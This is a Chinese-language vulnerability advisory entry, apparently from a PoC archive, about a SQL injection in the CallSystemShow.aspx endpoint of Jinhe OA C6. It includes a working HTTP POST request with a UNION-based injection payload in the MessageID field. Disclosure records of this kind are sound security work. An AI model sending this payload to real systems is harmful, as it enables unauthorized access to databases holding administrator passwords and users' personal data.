---
title: 金和OA CallSystemShow.aspx SQL注入漏洞
cve: ''
severity: 中危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-08-12'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9896.html
biupoc_url: https://poc.biu.life/ti/MkCEeNQJIGiHaSNL3RQ9NUKE7c22VodwnJJZFM5zXlSEQk3TTl6FgkYnDIodGgkLQMyLbe8ADNav7hZoAfgQXTJgwjIU
references:
- https://cn-sec.com/archives/5001095.html
- https://mrxn.net/jswz/jhsoft-CallSystemShow-sqli.html
- https://www.wlaqsys.com/archives/11826
- https://cn-sec.com/archives/tag/%E9%87%91%E5%92%8Coa
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/8
---

# 金和OA CallSystemShow.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MkCEeNQJIGiHaSNL3RQ9NUKE7c22VodwnJJZFM5zXlSEQk3TTl6FgkYnDIodGgkLQMyLbe8ADNav7hZoAfgQXTJgwjIU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-08-12
- **PoC 状态**：Public

## 描述

金和OA C6 CallSystemShow.aspx 接口处存在SQL注入漏洞，攻击者除了可以利用 SQL注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
POST /c6/JHBase.Web.Menu/CallSystemShow.aspx/ HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.21 (KHTML, like Gecko) Chrome/41.0.2228.0 Safari/537.21
Accept-Encoding: gzip, deflate
Accept: */*
Content-Type: application/x-www-form-urlencoded

MessageID=%27+UNION+ALL+SELECT+NULL%2CNULL%2C%40%40VERSION%2CNULL--
```

独立文件：[`pocs/2025/2025_金和oa-callsystemshow-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-callsystemshow-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9896.html
- https://cn-sec.com/archives/5001095.html
- https://mrxn.net/jswz/jhsoft-CallSystemShow-sqli.html
- https://www.wlaqsys.com/archives/11826
- https://cn-sec.com/archives/tag/%E9%87%91%E5%92%8Coa
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/8
